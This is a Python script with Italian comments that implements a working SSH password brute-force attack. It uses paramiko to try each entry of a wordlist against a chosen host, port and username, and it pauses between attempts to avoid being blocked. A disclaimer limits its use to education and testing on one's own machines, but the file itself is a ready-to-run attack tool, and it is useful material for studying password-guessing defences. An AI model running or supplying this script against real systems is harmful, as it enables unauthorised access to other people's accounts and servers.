#!/usr/bin/env python3
"""
Programma per attacco Brute-Force su servizio SSH.
Uso: python3 brute_force_ssh.py <host> <porta> <username> <file_wordlist>
Esempio: python3 brute_force_ssh.py localhost 22 kali passwords.txt

ATTENZIONE: Questo programma è solo per scopi educativi e test su macchine proprie.
Non utilizzarlo per attaccare sistemi senza autorizzazione, è illegale.
"""

import paramiko
import sys
import time

def brute_force_ssh(host, port, username, wordlist_file):
    """
    Funzione per eseguire brute-force su SSH.
    """
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())

    try:
        with open(wordlist_file, 'r') as f:
            passwords = f.readlines()
    except FileNotFoundError:
        print(f"Errore: File wordlist '{wordlist_file}' non trovato.")
        return None

    print(f"Iniziando brute-force su {host}:{port} con username '{username}'")
    print(f"Wordlist: {len(passwords)} password da provare.")

    for password in passwords:
        password = password.strip()
        if not password:
            continue
        try:
            print(f"Provando password: {password}")
            client.connect(host, port=port, username=username, password=password, timeout=5)
            print(f"SUCCESSO! Password trovata: {password}")
            client.close()
            return password
        except paramiko.AuthenticationException:
            print(f"Fallito: {password}")
        except paramiko.SSHException as e:
            print(f"Errore SSH: {e}")
        except Exception as e:
            print(f"Errore generale: {e}")
        time.sleep(0.1)  # Piccola pausa per evitare blocco

    client.close()
    print("Nessuna password valida trovata.")
    return None

if __name__ == "__main__":
    if len(sys.argv) != 5:
        print("Uso: python3 brute_force_ssh.py <host> <porta> <username> <file_wordlist>")
        sys.exit(1)

    host = sys.argv[1]
    port = int(sys.argv[2])
    username = sys.argv[3]
    wordlist = sys.argv[4]

    result = brute_force_ssh(host, port, username, wordlist)
    if result:
        print(f"Password trovata: {result}")
    else:
        print("Brute-force completato senza successo.")
